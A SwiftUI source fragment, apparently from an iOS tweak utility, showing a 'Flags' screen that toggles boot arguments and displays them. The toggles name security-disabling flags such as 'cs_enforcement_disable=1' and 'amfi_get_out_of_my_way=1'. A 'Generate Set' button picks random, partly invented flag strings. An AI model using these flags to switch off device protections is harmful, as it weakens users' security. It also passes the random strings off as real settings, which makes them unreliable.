    private var customFlags: [String] {
        customRaw.split(separator: ",").map(String.init).filter { !$0.isEmpty }
    }

    private var builtInFlags: [String] {
        var result: [String] = []
        if taskAllow { result.append("get-task-allow") }
        if csEnforcement { result.append("cs_enforcement_disable=1") }
        if amfi { result.append("amfi_get_out_of_my_way=1") }
        if taskForPid { result.append("task_for_pid-allow") }
        return result
    }

    var body: some View {
        NavigationStack {
            ZStack {
                Color.appBackground(theme).ignoresSafeArea()

                ScrollView {
                    VStack(alignment: .leading, spacing: Layout.section) {
                        PageTitle(title: "Flags", subtitle: "Boot arguments")

                        VStack(alignment: .leading, spacing: Layout.row) {
                            SectionHeader(title: "Boot Flags", icon: "flag.fill")
                            TweakToggle(title: "Task Allow", isOn: $taskAllow)
                            TweakToggle(title: "Code Signing", isOn: $csEnforcement)
                            TweakToggle(title: "AMFI", isOn: $amfi)
                            TweakToggle(title: "Task For PID", isOn: $taskForPid)
                        }
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .appCard()

                        VStack(alignment: .leading, spacing: Layout.row) {
                            SectionHeader(title: "Custom Flags", icon: "plus.circle.fill")

                            HStack(spacing: 10) {
                                TextField("flag=value", text: $newFlag)
                                    .textFieldStyle(.roundedBorder)
                                Button {
                                    let value = newFlag.trimmingCharacters(in: .whitespacesAndNewlines)
                                    guard !value.isEmpty else { return }
                                    if haptics { UIImpactFeedbackGenerator(style: .light).impactOccurred() }
                                    var all = customFlags
                                    all.append(value)
                                    customRaw = all.joined(separator: ",")
                                    newFlag = ""
                                } label: {
                                    Image(systemName: "plus.circle.fill")
                                        .font(.title3)
                                        .foregroundStyle(Color.appAccent(accent))
                                }
                                .buttonStyle(.plain)
                            }

                            ForEach(customFlags, id: \.self) { flag in
                                HStack(spacing: 8) {
                                    Text(flag)
                                        .font(.system(.subheadline, design: .monospaced))
                                        .foregroundStyle(.white)
                                    Spacer(minLength: 0)
                                    Button {
                                        customRaw = customFlags.filter { $0 != flag }.joined(separator: ",")
                                    } label: {
                                        Image(systemName: "xmark.circle.fill")
                                            .foregroundStyle(.gray)
                                    }
                                    .buttonStyle(.plain)
                                }
                            }

                            Button("Generate Set") {
                                let pool = ["vm.numa", "debug.allowed", "kern.hv_vmm_present=1", "cs.enforcement=0", "amfi.verbose=1", "iokit.verbose=1"]
                                customRaw = (0..<4).compactMap { _ in pool.randomElement() }.joined(separator: ",")
                            }
                            .foregroundStyle(Color.appAccent(accent))
                        }
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .appCard()

                        VStack(alignment: .leading, spacing: Layout.row) {
                            SectionHeader(title: "Active", icon: "checkmark.circle.fill")
                            if (builtInFlags + customFlags).isEmpty {
                                Text("No flags enabled")
                                    .font(.subheadline)
                                    .foregroundStyle(.gray)
                            } else {
                                ForEach(builtInFlags + customFlags, id: \.self) { flag in
                                    Text(flag)
                                        .font(.system(.subheadline, design: .monospaced))
                                        .foregroundStyle(.white)
                                }
                            }
                        }
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .appCard()
                    }
                    .padding(.horizontal, Layout.page)
                    .padding(.bottom, Layout.bottom)
                }
                .scrollIndicators(.hidden)
            }
            .navigationBarHidden(true)
        }
    }
}
